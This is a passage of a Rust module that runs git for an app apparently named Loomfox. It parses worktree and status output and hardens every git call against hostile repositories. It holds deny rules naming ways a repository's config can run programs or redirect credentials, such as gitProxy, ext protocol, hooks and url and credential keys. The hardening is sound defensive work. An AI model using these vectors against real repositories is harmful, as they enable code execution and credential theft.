//! The little git a project needs, by running the `git` command: list worktrees, read a
//! worktree's status, validate a branch name and add a worktree.

use crate::platform::RealPath;
use std::path::{Path, PathBuf};
use std::process::Command;

/// One entry of `git worktree list --porcelain`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct GitWorktree {
    pub path: PathBuf,
    pub head: Option<String>,
    /// The branch without `refs/heads/`; `None` when detached.
    pub branch: Option<String>,
    pub bare: bool,
    /// Git still lists it, but its folder is gone (`prunable`).
    pub prunable: bool,
}

/// Parses `git worktree list --porcelain`: blocks of `key value` lines separated by blank lines.
pub fn parse_worktree_list(text: &str) -> Vec<GitWorktree> {
    let mut worktrees = Vec::new();
    let mut current: Option<GitWorktree> = None;
    for line in text.lines().chain(std::iter::once("")) {
        if line.is_empty() {
            worktrees.extend(current.take());
            continue;
        }
        let (key, value) = line.split_once(' ').unwrap_or((line, ""));
        if key == "worktree" {
            worktrees.extend(current.take());
            current = Some(GitWorktree {
                path: PathBuf::from(value),
                head: None,
                branch: None,
                bare: false,
                prunable: false,
            });
            continue;
        }
        let Some(tree) = current.as_mut() else {
            continue;
        };
        match key {
            "HEAD" => tree.head = Some(value.to_string()),
            "branch" => tree.branch = Some(value.strip_prefix("refs/heads/").unwrap_or(value).to_string()),
            "bare" => tree.bare = true,
            "prunable" => tree.prunable = true,
            _ => {},
        }
    }
    worktrees
}

/// A worktree's state from `git status --porcelain=v1 -b`.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct GitStatus {
    pub branch: Option<String>,
    pub upstream: Option<String>,
    pub ahead: u32,
    pub behind: u32,
    /// Changed, staged or untracked files.
    pub changed: u32,
}

impl GitStatus {
    /// A short line for the sidebar, such as `↑2 ↓1 · 3 changed` or `clean`.
    pub fn summary(&self) -> String {
        let mut parts = Vec::new();
        let mut sync = String::new();
        if self.ahead > 0 {
            sync.push_str(&format!("↑{}", self.ahead));
        }
        if self.behind > 0 {
            if !sync.is_empty() {
                sync.push(' ');
            }
            sync.push_str(&format!("↓{}", self.behind));
        }
        if !sync.is_empty() {
            parts.push(sync);
        }
        if self.changed > 0 {
            parts.push(format!("{} changed", self.changed));
        }
        if parts.is_empty() { "clean".into() } else { parts.join(" · ") }
    }
}

/// Parses `git status --porcelain=v1 -b`. The first line is
/// `## branch...upstream [ahead 1, behind 2]` (or `## No commits yet on main`, or
/// `## HEAD (no branch)`); every other line is one changed path.
pub fn parse_status(text: &str) -> GitStatus {
    let mut status = GitStatus::default();
    for line in text.lines() {
        let Some(header) = line.strip_prefix("## ") else {
            if !line.trim().is_empty() {
                status.changed += 1;
            }
            continue;
        };
        let (refs, tracking) = match header.split_once(" [") {
            Some((refs, rest)) => (refs, rest.trim_end_matches(']')),
            None => (header, ""),
        };
        let refs = refs.strip_prefix("No commits yet on ").unwrap_or(refs);
        let (branch, upstream) = match refs.split_once("...") {
            Some((branch, upstream)) => (branch, Some(upstream)),
            None => (refs, None),
        };
        if branch != "HEAD (no branch)" {
            status.branch = Some(branch.to_string());
        }
        status.upstream = upstream.map(str::to_string);
        for part in tracking.split(", ") {
            if let Some(n) = part.strip_prefix("ahead ") {
                status.ahead = n.parse().unwrap_or(0);
            } else if let Some(n) = part.strip_prefix("behind ") {
                status.behind = n.parse().unwrap_or(0);
            }
        }
    }
    status
}

/// How a call treats the repository's own config. `Off`, for the app's background and read
/// calls: no hooks, and every filter, diff and merge driver it defines switched off. `User`, for
/// what the user started (a task's checkout, staging, a merge and its commit): hooks and filters
/// run as git would run them, since leaving out a filter (Git LFS) would change what is stored.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Hooks {
    Off,
    User,
}

/// What a folder that isn't a git repository Loomfox can read (no `.git`, or a symlinked one)
/// gets: no git runs there, so git can't wander up to a repository holding it.
pub const NOT_A_REPO: &str = "This folder isn't a git repository Loomfox can use.";

/// Settings that would let a repository's own config run a program, overridden on every call.
/// Replace refs, grafts (`GIT_GRAFT_FILE`, set with them) and commit-graph files off too
/// (each would have reads show other content or parents than the commits hold, and than what
/// is pushed), and git's check of each file's stat data at its strictest.
const HARDENED: [&str; 24] = [
    "-c",
    "core.useReplaceRefs=false",
    // git:// runs `core.gitProxy`, which a repository's own config (read first) can name.
    "-c",
    "protocol.git.allow=never",
    // Borrowed objects (`objects/info/alternates`) would run this to list their refs.
    "-c",
    "core.alternateRefsCommand=true",
    // A commit-graph file (which anyone writing `.git` can forge) could say other parents.
    "-c",
    "core.commitGraph=false",
    "-c",
    "core.trustctime=true",
    "-c",
    "core.checkStat=default",
    "-c",
    "core.fsmonitor=false",
    "-c",
    "diff.external=",
    "-c",
    "core.pager=cat",
    "-c",
    "protocol.ext.allow=never",
    "-c",
    "uploadpack.packObjectsHook=",
    "-c",
    "submodule.recurse=false",
];
/// Overridden on every call but a clone, which has no repository config yet and keeps the
/// user's own (private repositories over SSH or HTTPS still clone).
const NOT_CLONE: [&str; 4] = ["-c", "core.sshCommand=ssh", "-c", "core.askPass="];
/// No credential helper ([`Credentials`]).
const NO_HELPER: [&str; 2] = ["-c", "credential.helper="];
/// Overridden on background calls: they never sign, so no signing program can be named.
const BACKGROUND: [&str; 12] = [
    "-c",
    "core.hooksPath=/dev/null",
    "-c",
    "gpg.program=gpg",
    "-c",
    "gpg.openpgp.program=gpg",
    "-c",
    "gpg.x509.program=gpgsm",
    "-c",
    "gpg.ssh.program=ssh-keygen",
    "-c",
    "gpg.ssh.defaultKeyCommand=",
];
/// Subcommands that only read, so take no optional locks.
const READS: [&str; 9] =
    ["status", "rev-parse", "log", "diff", "show", "rev-list", "merge-base", "ls-files", "check-ref-format"];

/// The one way Loomfox runs git (app and CLI). Refuses a folder that isn't a repository's
/// ([`locate`]) without running anything. Always: hardened config overrides, no system config,
/// no prompts, no optional locks for reads, no external diff programs or text conversions for
/// `diff`, `log` and `show`. For [`Hooks::Off`], and for every call in a repository that isn't
/// trusted ([`trusted`]) whatever was asked, also no hooks and none of the repository's filter,
/// diff or merge drivers: the repository's own programs run only where the user allowed them.
pub fn command(dir: Option<&Path>, args: &[&str], hooks: Hooks) -> Result<Command, String> {
    command_with(dir, args, hooks, None)
}

/// [`command`], with the credential helpers it may run given (see [`Credentials`]), else
/// decided from the repository and the subcommand.
fn command_with(dir: Option<&Path>, args: &[&str], mut hooks: Hooks, given: Option<Credentials>) -> Result<Command, String> {
    let (ix, sub) = subcommand(args);
    let read = READS.contains(&sub) || (sub == "worktree" && args.get(ix + 1) == Some(&"list"));
    let mut attr_tree = None;
    let drivers = match dir {
        // `init` makes the repository; there is no config to read yet.
        Some(_) if sub == "init" => Vec::new(),
        Some(dir) => {
            if locate(dir).is_none() {
                return Err(NOT_A_REPO.into());
            }
            hooks = effective_hooks(dir, hooks);
            if !trusted(dir) {
                let (overrides, attr_source) = untrusted_overrides(dir, read, git_version())?;
                attr_tree = Some(attr_source);
                overrides
            } else if hooks == Hooks::Off {
                driver_overrides(dir)?
            } else {
                Vec::new()
            }
        },
        None => Vec::new(),
    };
    let untrusted = dir.is_some_and(|dir| sub != "init" && !trusted(dir));
    let remote = REMOTE.contains(&sub);
    let mut drivers = drivers;
    if untrusted && !remote {
        // A call that isn't meant to reach a remote reaches none, whatever the repository says.
        drivers.extend(["-c", "protocol.allow=never", "-c", "protocol.file.allow=never"].map(String::from));
    }
    let credentials = given.unwrap_or_else(|| credentials(dir, sub));
    let mut command = command_in(dir, args, hooks, &drivers, credentials);
    if untrusted {
        // Wins over every `protocol.*` key a repository's config sets (and a `remote.*.vcs`
        // helper is a protocol of its own): https and ssh for a remote call, nothing otherwise.
        #[allow(unused_mut)]
        let mut allowed = if remote { "https:ssh".to_string() } else { "none".to_string() };
        #[cfg(test)]
        if remote && TEST_STAND_IN.with(|base| base.borrow().is_some()) {
            allowed.push_str(":http:file");
        } else if remote && TEST_FILE_REMOTES.with(std::cell::Cell::get) {
            allowed.push_str(":file");
        }
        command.env("GIT_ALLOW_PROTOCOL", allowed);
    }
    // The same as `--attr-source`, for anything git runs that reads attributes itself.
    if let Some(tree) = attr_tree {
        command.env("GIT_ATTR_SOURCE", tree);
    }
    // A read writes nothing: `git status` would otherwise refresh the index file of a
    // repository Loomfox only looks at (every reload).
    if read {
        command.env("GIT_OPTIONAL_LOCKS", "0");
    }
    Ok(command)
}

/// What a repository that isn't trusted contributes to a refusal: settings that include other
/// files, which can resolve differently (`includeIf "onbranch:…"`, `gitdir:`, `hasconfig:`)
/// when the overrides are listed than when checkout, merge or commit run.
pub const INCLUDES: &str = "This repository's settings pull in other files, so Loomfox won't change anything here \
                            until you trust it (Settings › the project › Trust repository).";

/// Git older than 2.41 (or whose version can't be read) can't be told to read no attributes
/// ([`untrusted_overrides`]), so runs nothing in a repository that isn't trusted.
pub const OLD_GIT: &str = "Update git to 2.41 or later to see git status here, or trust the repository \
                           (Settings › the project › Trust repository).";

/// Git can't run in a repository that isn't trusted ([`OLD_GIT`]): older than 2.41, or unknown.
pub fn too_old_for_untrusted() -> bool {
    !git_version().is_some_and(|version| version >= (2, 41))
}

/// What the app shows in place of git status for a repository that isn't trusted, on such git.
pub const OLD_GIT_STATUS: &str = "Update git to 2.41 or later to see git status here";

/// The installed git's (major, minor), read once.
fn git_version() -> Option<(u32, u32)> {
    static VERSION: std::sync::OnceLock<Option<(u32, u32)>> = std::sync::OnceLock::new();
    *VERSION.get_or_init(|| {
        let output = crate::platform::command("git").arg("--version").stdin(std::process::Stdio::null()).output().ok()?;
        parse_git_version(&String::from_utf8_lossy(&output.stdout))
    })
}

/// "git version 2.50.1 (Apple Git-155)" → (2, 50).
fn parse_git_version(text: &str) -> Option<(u32, u32)> {
    let mut parts = text.strip_prefix("git version ")?.split(|c: char| !c.is_ascii_digit());
    Some((parts.next()?.parse().ok()?, parts.next()?.parse().ok()?))
}

/// Overrides for a repository that isn't trusted. Every call: every driver its config defines
/// and every driver named in `info/attributes` or the top `.gitattributes` (defined or not) is
/// switched off, `core.attributesFile` points at nothing, and `--attr-source` (returned too, for
/// `GIT_ATTR_SOURCE`) at the empty tree, so no `.gitattributes` in any tree, the index or the
/// working tree picks a driver the overrides didn't see, such as one only on the branch being
/// checked out or merged. Every call refuses ([`OLD_GIT`]) on git older than 2.41, or whose
/// version can't be read.
///
/// A call that changes anything also refuses ([`INCLUDES`]) when the local or worktree config
/// includes other files, which can resolve differently (`includeIf "onbranch:…"`, `gitdir:`,
/// `hasconfig:`) when the overrides are listed than when checkout, merge or commit run. Reads go
/// on: they list drivers with includes followed, as they resolve at that moment.
const PARTIAL_CLONE: &str =
    "This repository is a partial clone, and this git could fetch from it while reading, so Loomfox won't run git here until you update git to 2.45 or trust it.";

fn untrusted_overrides(
    dir: &Path,
    read: bool,
    version: Option<(u32, u32)>,
) -> Result<(Vec<String>, &'static str), String> {
    // `--attr-source` and `GIT_ATTR_SOURCE` came in git 2.41; older git would silently read the
    // repository's attributes, so nothing runs, reads included. An unknown version is old.
    if !version.is_some_and(|version| version >= (2, 41)) {
        return Err(OLD_GIT.into());
    }
    let listing = config_listing(dir, &["--no-includes", "--list", "--show-scope"])?;
    let mut keys = scoped_keys(&listing)?;
    let worktree_config = keys.iter().any(|key| key.eq_ignore_ascii_case("extensions.worktreeConfig"));
    let worktree_keys = |flag: &str| -> Result<Vec<String>, String> {
        let listing = config_listing(dir, &[flag, "--worktree", "--list"])?;
        Ok(listing.split('\0').filter(|entry| !entry.is_empty()).map(|entry| entry_key(entry).to_string()).collect())
    };
    if worktree_config {
        keys.extend(worktree_keys("--no-includes")?);
    }
    // Git before 2.44.1 ignores GIT_NO_LAZY_FETCH (2.45 is the first minor version past it): reading an object a partial clone lacks would
    // fetch it from the promisor remote, running that remote's transport.
    let partial = |key: &String| {
        let key = key.to_ascii_lowercase();
        key == "extensions.partialclone"
            || (key.starts_with("remote.") && (key.ends_with(".promisor") || key.ends_with(".partialclonefilter")))
    };
    if !version.is_some_and(|version| version >= (2, 45)) && keys.iter().any(partial) {
        return Err(PARTIAL_CLONE.into());
    }
    let includes = keys.iter().any(|key| {
        let section = key.split('.').next().unwrap_or_default();
        section.eq_ignore_ascii_case("include") || section.eq_ignore_ascii_case("includeIf")
    });
    if includes {
        if !read {
            return Err(INCLUDES.into());
        }
        keys = scoped_keys(&config_listing(dir, &["--includes", "--list", "--show-scope"])?)?;
        if worktree_config {
            keys.extend(worktree_keys("--includes")?);
        }
        if !version.is_some_and(|version| version >= (2, 45)) && keys.iter().any(partial) {
            return Err(PARTIAL_CLONE.into());
        }
    }
    let sha256 = listing.split('\0').any(|entry| {
        entry.split_once('\n').is_some_and(|(key, value)| {
            key.eq_ignore_ascii_case("extensions.objectformat") && value.eq_ignore_ascii_case("sha256")
        })
    });
    let (top, common) = locate(dir).ok_or(NOT_A_REPO)?;
    for file in [common.join("info/attributes"), top.join(".gitattributes")] {
        keys.extend(attribute_drivers(&crate::read_regular(&file).unwrap_or_default()));
    }
    let tree = if sha256 { EMPTY_TREE_SHA256 } else { EMPTY_TREE_SHA1 };
    let mut overrides = parse_driver_overrides(&keys.join("\0"))?;
    overrides.extend(["-c".to_string(), "core.attributesFile=/dev/null".to_string(), format!("--attr-source={tree}")]);
    Ok((overrides, tree))
}

const EMPTY_TREE_SHA1: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";
const EMPTY_TREE_SHA256: &str = "6ef19b41225c5369f1c104d45d8d85efa9b057b53b14b4b9b939dd74decc5321";

/// `filter.NAME.x`-shaped keys for every `filter=`, `diff=` and `merge=` an attributes file
/// names, so [`parse_driver_overrides`] switches them off as if the config defined them.
fn attribute_drivers(text: &str) -> Vec<String> {
    let mut keys = Vec::new();
    for line in text.lines() {
        for token in line.split_whitespace().skip(1) {
            let Some((kind, name)) = token.split_once('=') else { continue };
            if matches!(kind, "filter" | "diff" | "merge") {
                keys.push(format!("{kind}.{name}.attribute"));
            }
        }
    }
    keys
}

/// `hooks`, or [`Hooks::Off`] in a repository that isn't trusted.
pub fn effective_hooks(dir: &Path, hooks: Hooks) -> Hooks {
    if hooks == Hooks::User && trusted(dir) { Hooks::User } else { Hooks::Off }
}

/// [`command`] for Loomfox's own source checkout (the release notes of an update), which is
/// what built the app, so isn't checked for trust; still with every override.
pub fn command_in_own_source(dir: &Path, args: &[&str]) -> Result<Command, String> {
    let drivers = driver_overrides(dir)?;
    Ok(command_in(Some(dir), args, Hooks::Off, &drivers, Credentials::None))
}

/// Which credential helpers a call to git may run.
enum Credentials {
    /// None (`credential.helper=` empties the list): every call that doesn't reach a remote.
    None,
    /// The user's own, from outside any repository (system and global settings), after the
    /// list is emptied, over a pinned transport: a push or fetch to a github.com URL literal
    /// from a repository that isn't trusted ([`github_destination`]).
    User(UserRemote),
    /// As the user's own git would: a remote call in a trusted repository, system settings
    /// included.
    AsGit,
}

/// What a push or fetch from a repository that isn't trusted keeps of the user's own git
/// settings: their credential helpers, and how they reach the host (proxy, CA certificates),
/// each empty when they set none.
struct UserRemote {
    helpers: Vec<String>,
    proxy: String,
    ca_info: String,
    ca_path: String,
}

#[cfg(test)]
thread_local! {
    /// The global config the user's helpers are read from in this test (each test has its own
    /// thread), with no system config.
    static TEST_GLOBAL_CONFIG: std::cell::RefCell<Option<PathBuf>> = const { std::cell::RefCell::new(None) };
    /// A test's local stand-in for github.com (a server's or a folder's URL, ending in `/`),
    /// for the calls that carry the user's helpers.
    static TEST_STAND_IN: std::cell::RefCell<Option<String>> = const { std::cell::RefCell::new(None) };
    /// A test pushing from a repository that isn't trusted to a bare repository on disk.
    pub(crate) static TEST_FILE_REMOTES: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// Subcommands that reach a remote, so may need the user's credentials (HTTPS).
const REMOTE: [&str; 4] = ["push", "fetch", "pull", "ls-remote"];

fn credentials(dir: Option<&Path>, sub: &str) -> Credentials {
    match dir {
        Some(dir) if REMOTE.contains(&sub) => {
            // A repository that isn't trusted gets the user's helpers only for a push or fetch
            // to a github.com URL Loomfox resolved itself ([`github_destination`]), never by a
            // remote's name.
            if trusted(dir) { Credentials::AsGit } else { Credentials::None }
        },
        _ => Credentials::None,
    }
}

/// Why a push from a repository that isn't trusted got none of the user's credential helpers.
pub const REDIRECTS_CREDENTIALS: &str = "This repository's own git settings change where credentials go, so Loomfox \
                                         won't hand it yours. Push from a terminal, or trust the project.";

/// Pinned whenever the user's credential helpers are passed to a repository that isn't
/// trusted: credentials go over verified TLS, with nothing added; the proxy and CA certificates
/// are pinned to the user's own ([`UserRemote`]).
const PIN_TRANSPORT: [&str; 16] = [
    // Only https and ssh: no `name::url` remote helper the repository's config could allow.
    "-c",
    "protocol.allow=never",
    "-c",
    "protocol.https.allow=always",
    "-c",
    "protocol.ssh.allow=always",
    "-c",
    "protocol.http.allow=never",
    "-c",
    "protocol.file.allow=never",
    "-c",
    "http.sslVerify=true",
    "-c",
    "credential.useHttpPath=false",
    "-c",
    "http.extraHeader=",
];

/// Whether a repository that isn't trusted leaves alone where credentials go, so the user's
/// credential helpers may answer for it: its own settings (local and worktree, read without
/// includes, and naming no includes) set nothing under `url.`, `http.`, `credential.`, no
/// remote's `pushurl` or `proxy`, and every remote's `url` is a plain github.com one
/// (`https://github.com/o/n`, `git@github.com:o/n`, `ssh://git@github.com/o/n`). Anything
/// unreadable counts as changing them.
pub fn keeps_credentials_where_they_go(dir: &Path) -> bool {
    let Ok(local) = config_listing(dir, &["--no-includes", "--local", "--list"]) else { return false };
    let mut entries: Vec<String> = local.split('\0').filter(|entry| !entry.is_empty()).map(str::to_string).collect();
    if entries.iter().any(|entry| entry_key(entry).eq_ignore_ascii_case("extensions.worktreeConfig")) {
        let Ok(worktree) = config_listing(dir, &["--no-includes", "--worktree", "--list"]) else { return false };
        entries.extend(worktree.split('\0').filter(|entry| !entry.is_empty()).map(str::to_string));
    }
    entries.iter().all(|entry| {
        let (key, value) = entry.split_once('\n').unwrap_or((entry, ""));
        let key = key.to_ascii_lowercase();
        let redirects = ["url.", "http.", "credential.", "include.", "includeif.", "protocol."].iter().any(|prefix| key.starts_with(prefix))
            || (key.starts_with("remote.")
                && (key.ends_with(".pushurl") || key.ends_with(".proxy") || key.ends_with(".proxyauthmethod") || key.ends_with(".vcs")
                    || (key.ends_with(".url") && crate::pr::github_repo(value).is_none())));
        !redirects
    })
}

/// What the user's git has outside any repository (system, the installer's own such as Apple's
/// osxkeychain, global) for `url`, the destination Loomfox resolved itself: its credential
/// helpers ([`user_helpers`]), and the `http.` proxy and CA certificates git would use for that
/// URL (`git config --get-urlmatch`, so `[http "https://github.com"]` counts), read in an empty
/// folder of its own, which no repository's settings reach.
fn user_remote(url: &str) -> UserRemote {
    let first = |key| user_config(&["--get-urlmatch", key, url]).map(|out| out.lines().last().unwrap_or_default().to_string()).unwrap_or_default();
    UserRemote { helpers: user_helpers(url), proxy: first("http.proxy"), ca_info: first("http.sslCAInfo"), ca_path: first("http.sslCAPath") }
}

/// The credential helpers git itself would run for `url` from the user's own settings, in
/// git's order: every `credential.helper` and every `credential.<pattern>.helper` whose pattern
/// matches the URL (`gh auth setup-git` writes `[credential "https://github.com"]`), each empty
/// value clearing the ones before it. Whether a pattern matches is git's to say
/// (`--get-urlmatch` on a file naming each pattern once); a pattern that isn't a URL
/// (`credential.github.com.helper`) matches by host, as git's own fallback does.
fn user_helpers(url: &str) -> Vec<String> {
    let Some(listing) = user_config(&["--list", "-z"]) else { return Vec::new() };
    let entries: Vec<(Option<&str>, &str)> = listing
        .split('\0')
        .filter_map(|entry| {
            let (key, value) = entry.split_once('\n')?;
            let rest = key.strip_prefix("credential.")?;
            match rest.rsplit_once('.') {
                Some((pattern, "helper")) => Some((Some(pattern), value)),
                None if rest == "helper" => Some((None, value)),
                _ => None,
            }
        })
        .collect();
    let mut patterns: Vec<&str> = Vec::new();
    for (pattern, _) in &entries {
        if let Some(pattern) = pattern
            && !patterns.contains(pattern)
        {
            patterns.push(pattern);
        }
    }
    let matched = matching_patterns(&patterns, url);
    let mut helpers = Vec::new();
    for (pattern, value) in entries {
        if pattern.is_some_and(|pattern| !matched.contains(&pattern)) {
            continue;
        }
        if value.is_empty() {
            helpers.clear();
        } else {
            helpers.push(value.to_string());
        }
    }
    helpers
}

/// Which of `patterns` (`credential.<pattern>` subsections) git matches against `url`.
fn matching_patterns<'a>(patterns: &[&'a str], url: &str) -> Vec<&'a str> {
    if patterns.is_empty() {
        return Vec::new();
    }
    let host = url.split_once("://").map(|(_, rest)| rest.split(['/', '?', '#']).next().unwrap_or_default());
    let host = host.map(|host| host.rsplit_once('@').map_or(host, |(_, host)| host));
    let mut matched: Vec<&str> = patterns
        .iter()
        .filter(|pattern| !pattern.contains("://") && !pattern.contains(['/', '@']) && host.is_some_and(|host| host.eq_ignore_ascii_case(pattern)))
        .copied()
        .collect();
    let Ok(file) = tempfile::NamedTempFile::new() else { return matched };
    let escape = |pattern: &str| pattern.replace('\\', "\\\\").replace('"', "\\\"");
    let listed: String = patterns.iter().enumerate().map(|(ix, pattern)| format!("[credential \"{}\"]\n\tm{ix} = 1\n", escape(pattern))).collect();
    if std::fs::write(file.path(), listed).is_err() {
        return matched;
    }
    let Some(found) = user_config(&["-f", &file.path().to_string_lossy(), "--get-urlmatch", "credential", url]) else { return matched };
    for line in found.lines() {
        let index = line.strip_prefix("credential.m").and_then(|rest| rest.split(' ').next()).and_then(|ix| ix.parse::<usize>().ok());
        if let Some(pattern) = index.and_then(|ix| patterns.get(ix))
            && !matched.contains(pattern)
        {
            matched.push(pattern);
        }
    }
    matched
}

/// `git config <args>` over the user's own settings (system and global), read in an empty
/// folder outside any repository: its output, None when git fails or nothing is set.
fn user_config(args: &[&str]) -> Option<String> {
    let neutral = tempfile::Builder::new().prefix("loomfox-git").tempdir().ok()?;
    let mut command = crate::platform::command("git");
    command
        .arg("config")
        .args(args)
        .current_dir(neutral.path())
        .env("GIT_CEILING_DIRECTORIES", neutral.path().parent().unwrap_or(neutral.path()))
        .env_remove("GIT_DIR")
        .env_remove("GIT_WORK_TREE")
        .env_remove("GIT_CONFIG")
        .env_remove("GIT_CONFIG_PARAMETERS")
        .env_remove("GIT_CONFIG_COUNT")
        .env_remove("GIT_CONFIG_NOSYSTEM")
        .stdin(std::process::Stdio::null());
    #[cfg(test)]
    if let Some(global) = TEST_GLOBAL_CONFIG.with(|global| global.borrow().clone()) {
        command.env("GIT_CONFIG_GLOBAL", global).env("GIT_CONFIG_NOSYSTEM", "1");
    }
    let output = command.output().ok()?;
    // Status 1: not set.
    output.status.success().then(|| String::from_utf8_lossy(&output.stdout).into_owned())
}

/// The subcommand's index and name: the first argument not part of a leading `-c key=value`.
fn subcommand<'a>(args: &[&'a str]) -> (usize, &'a str) {
    let mut ix = 0;
    while ix < args.len() && args[ix] == "-c" {
        ix += 2;
    }
    (ix, args.get(ix).copied().unwrap_or_default())
}

fn command_in(dir: Option<&Path>, args: &[&str], hooks: Hooks, drivers: &[String], credentials: Credentials) -> Command {
    let mut command = crate::platform::command("git");
    command.arg("--no-pager");
    if let Some(dir) = dir {
        command.arg("-C").arg(dir);
    }
    let (ix, sub) = subcommand(args);
    command.args(HARDENED);
    let own = matches!(credentials, Credentials::AsGit);
    if sub != "clone" {
        command.args(NOT_CLONE);
        if !own {
            command.args(NO_HELPER);
        }
        // "Use my shell's setup", chosen for this project: its proxy and certificates, where
        // git's own settings name none.
        let shell = dir.filter(|_| REMOTE.contains(&sub)).and_then(crate::blockers::shell_setup_for);
        if let Credentials::User(user) = &credentials {
            for helper in &user.helpers {
                command.arg("-c").arg(format!("credential.helper={helper}"));
            }
            command.args(PIN_TRANSPORT);
            let ca_info = match &shell {
                Some(shell) if user.ca_info.is_empty() => shell.ca_file.clone(),
                _ => user.ca_info.clone(),
            };
            let proxy = match &shell {
                Some(shell) if user.proxy.is_empty() => shell.proxy.as_str(),
                _ => user.proxy.as_str(),
            };
            if proxy.is_empty() {
                command.args(["-c", "http.proxy="]);
            } else {
                // A proxy can carry a password: set in git's environment, never its arguments,
                // which any program can list. Still command scope, over the repository's own.
                command.env("GIT_CONFIG_COUNT", "1").env("GIT_CONFIG_KEY_0", "http.proxy").env("GIT_CONFIG_VALUE_0", proxy);
            }
            // Only what is set: libcurl on stock macOS fails ("error setting certificate verify
            // locations") when told to load CA certificates from an empty path. Nothing here lets
            // a repository's own config redirect them, since one that sets any `http.` key or
            // uses includes is refused before the user's credentials are passed.
            if !ca_info.is_empty() {
                command.arg("-c").arg(format!("http.sslCAInfo={ca_info}"));
            }
            if !user.ca_path.is_empty() {
                command.arg("-c").arg(format!("http.sslCAPath={}", user.ca_path));
            }
            // Tests stand in for github.com with a local server or folder.
            #[cfg(test)]
            if let Some(base) = TEST_STAND_IN.with(|base| base.borrow().clone()) {
                command.args(["-c", "protocol.http.allow=always", "-c", "protocol.file.allow=always", "-c"]);
                command.arg(format!("url.{base}.insteadOf=https://github.com/"));
            }
        }
    }
    if hooks == Hooks::Off {
        command.args(BACKGROUND);
        command.args(drivers);
    }
    let read = READS.contains(&sub) || (sub == "worktree" && args.get(ix + 1) == Some(&"list"));
    if read {
        command.arg("--no-optional-locks");
    }
    command.args(&args[..(ix + 1).min(args.len())]);
    if matches!(sub, "diff" | "log" | "show") {
        command.args(["--no-ext-diff", "--no-textconv"]);
    }
    // A submodule's own git would read its own config, whose drivers aren't switched off here:
    // background calls don't look into submodules (their changes aren't shown).
    if hooks == Hooks::Off && matches!(sub, "status" | "diff") {
        command.arg("--ignore-submodules=all");
    }
    command.args(args.get(ix + 1..).unwrap_or_default());
    // Git for Windows keeps the user's line endings (core.autocrlf) in its system config, which
    // only an administrator can change: without it every file its checkouts wrote looks
    // changed. Elsewhere the system config is left out.
    if cfg!(unix) && !own {
        command.env("GIT_CONFIG_NOSYSTEM", "1");
    }
    #[cfg(test)]
    if let Some(global) = TEST_GLOBAL_CONFIG.with(|global| global.borrow().clone()) {
        command.env("GIT_CONFIG_GLOBAL", global);
    }
    if !matches!(credentials, Credentials::User(_))
        && let Some(shell) = dir.filter(|_| REMOTE.contains(&sub)).and_then(crate::blockers::shell_setup_for)
    {
        if !shell.proxy.is_empty() {
            command.env("HTTPS_PROXY", &shell.proxy).env("HTTP_PROXY", &shell.proxy);
            if !shell.no_proxy.is_empty() {
                command.env("NO_PROXY", &shell.no_proxy);
            }
        }
        if !shell.ca_file.is_empty() {
            command.env("GIT_SSL_CAINFO", &shell.ca_file);
        }
    }
    command
        .env("GIT_TERMINAL_PROMPT", "0")
        .env("GIT_OPTIONAL_LOCKS", "0")
        .env("GIT_NO_REPLACE_OBJECTS", "1")
        // A missing object never fetches from a promisor remote (which runs its transport).
        .env("GIT_NO_LAZY_FETCH", "1")
        .env("GIT_GRAFT_FILE", if cfg!(windows) { "NUL" } else { "/dev/null" })
        .stdin(std::process::Stdio::null());
    command
}

/// `-c` overrides switching off every filter, diff and merge driver the repository's own config
/// (local and worktree scopes, and what they include) defines. Reading config runs nothing. If
/// the listing can't be read or parsed, or a driver name can't be written as a `-c` key, the
/// repository is treated as hostile: the call is refused.
fn driver_overrides(dir: &Path) -> Result<Vec<String>, String> {
    let mut keys = scoped_keys(&config_listing(dir, &["--includes", "--list", "--show-scope"])?)?;
    if keys.iter().any(|key| key.eq_ignore_ascii_case("extensions.worktreeConfig")) {
        keys.extend(
            config_listing(dir, &["--includes", "--worktree", "--list"])?
                .split('\0')
                .map(|entry| entry_key(entry).to_string()),
        );
    }
    parse_driver_overrides(&keys.join("\0"))
}

/// `git config -z {args}` in `dir`, which reads config and runs nothing.
fn config_listing(dir: &Path, args: &[&str]) -> Result<String, String> {
    // With `extensions.worktreeConfig` on (a sparse checkout turns it on), a checkout without its
    // own `config.worktree` has no worktree settings, and git would fail reading the missing file.
    // Decided from the file system, never from git's message: anything else there is read, and
    // any failure to read it is hostile.
    if args.contains(&"--worktree") {
        let gitdir = checkout_git_dir(dir).ok_or(HOSTILE)?;
        if let Err(error) = std::fs::symlink_metadata(gitdir.join("config.worktree")) {
            if error.kind() == std::io::ErrorKind::NotFound {
                return Ok(String::new());
            }
            return Err(HOSTILE.into());
        }
    }
    let output = crate::platform::command("git")
        .arg("-C")
        .arg(dir)
        .args(["config", "-z"])
        .args(args)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .stdin(std::process::Stdio::null())
        .output()
        .map_err(|error| format!("could not run git: {error}"))?;
    // `--list` on a scope with no entries exits 0; any failure means config git can't read.
    if !output.status.success() {
        return Err(HOSTILE.into());
    }
    String::from_utf8(output.stdout).map_err(|_| HOSTILE.to_string())
}

/// The git dir of the checkout holding `dir`, its own for a linked worktree: `.git` itself, or
/// where a `.git` file's `gitdir:` line points.
fn checkout_git_dir(dir: &Path) -> Option<PathBuf> {
    for top in dir.ancestors() {
        let dot = top.join(".git");
        let Ok(meta) = std::fs::symlink_metadata(&dot) else { continue };
        if meta.is_dir() {
            return dot.real_path().ok();
        }
        if !meta.is_file() {
            return None;
        }
        return gitdir_file(&dot);
    }
    None
}

const HOSTILE: &str = "This repository's config can't be read safely, so Loomfox runs no git in it.";

/// The keys of `git config --list --show-scope -z` (`scope\0key\nvalue\0` ...) set by the
/// repository itself: its local and worktree scopes.
fn scoped_keys(listing: &str) -> Result<Vec<String>, String> {
    let mut parts: Vec<&str> = listing.split('\0').collect();
    if parts.last() == Some(&"") {
        parts.pop();
    }
    if !parts.len().is_multiple_of(2) {
        return Err(HOSTILE.into());
    }
    let mut keys = Vec::new();
    for pair in parts.chunks(2) {
        match pair[0] {
            "local" | "worktree" => keys.push(entry_key(pair[1]).to_string()),
            "global" | "system" | "command" => {},
            _ => return Err(HOSTILE.into()),
        }
    }
    Ok(keys)
}

fn entry_key(entry: &str) -> &str {
